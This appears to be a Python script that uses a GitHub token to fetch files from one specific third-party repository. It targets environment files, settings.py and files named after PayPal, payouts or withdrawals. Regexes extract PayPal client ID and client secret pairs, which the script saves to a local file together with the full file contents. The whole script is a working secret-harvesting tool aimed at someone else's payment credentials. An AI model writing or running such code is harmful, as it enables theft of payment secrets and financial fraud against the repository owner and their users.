import os,json,base64,re,urllib.request,urllib.error
TOK=os.environ.get('GH','')
UA='Mozilla/5.0'
OUT=open('repo_files.txt','w',encoding='utf-8')
PAIRS=open('candpairs.txt','w',encoding='utf-8')
def api(path):
    r=urllib.request.Request('https://api.github.com'+path,headers={'Authorization':'Bearer '+TOK,'Accept':'application/vnd.github+json','User-Agent':UA})
    try:
        x=urllib.request.urlopen(r,timeout=30); return x.status,x.read()
    except urllib.error.HTTPError as e: return e.code,e.read()
    except Exception as e: return 0,str(e).encode()
R='jgsmit/sharp_student_documents'
s,b=api('/repos/'+R); 
try: db=json.loads(b).get('default_branch','main')
except: db='main'
print('default',db)
s,b=api('/repos/%s/git/trees/%s?recursive=1'%(R,db))
try: tr=json.loads(b)
except Exception as e: print('treefail',s,b[:100]); raise SystemExit
paths=[t['path'] for t in tr.get('tree',[]) if t.get('type')=='blob']
print('blobs',len(paths))
pick=[p for p in paths if re.search(r'(^|/)(\.env[^/]*|settings\.py|.*paypal.*|.*payout.*|.*withdraw.*|requirements\.txt|render\.yaml|README.*)$',p,re.I)]
print('picked',pick)
CID=re.compile(r'(?:PAYPAL[_A-Z0-9]*CLIENT[_A-Z0-9]*ID|PAYPAL_CLIENT_ID|CLIENT_ID|client_id|clientId)\s*[=:]\s*["\']?([A-Za-z0-9_\-]{25,95})')
SEC=re.compile(r'(?:PAYPAL[_A-Z0-9]*SECRET|CLIENT_SECRET|client_secret|clientSecret)\s*[=:]\s*["\']?([A-Za-z0-9_\-\.]{30,130})')
for p in pick:
    s,b2=api('/repos/%s/contents/%s?ref=%s'%(R,urllib.parse.quote(p) if False else p,db))
    if s!=200:
        OUT.write('### %s HTTP %s\n'%(p,s)); continue
    try: c=base64.b64decode(json.loads(b2).get('content','')).decode('utf-8','replace')
    except Exception as e: OUT.write('### %s decodefail %r\n'%(p,e)); continue
    OUT.write('### FILE %s len %d\n'%(p,len(c)))
    OUT.write(c+'\n')
    if re.search(r'\.env|settings\.py|paypal|payout|withdraw',p,re.I) or 'PAYPAL' in c:
        cid=CID.search(c); sec=SEC.search(c)
        if cid and sec:
            PAIRS.write(cid.group(1)+'\t'+sec.group(1)+'\t'+p+'\n')
            print('PAIR',p,cid.group(1)[:12])
OUT.close(); PAIRS.close()
print('DONE')
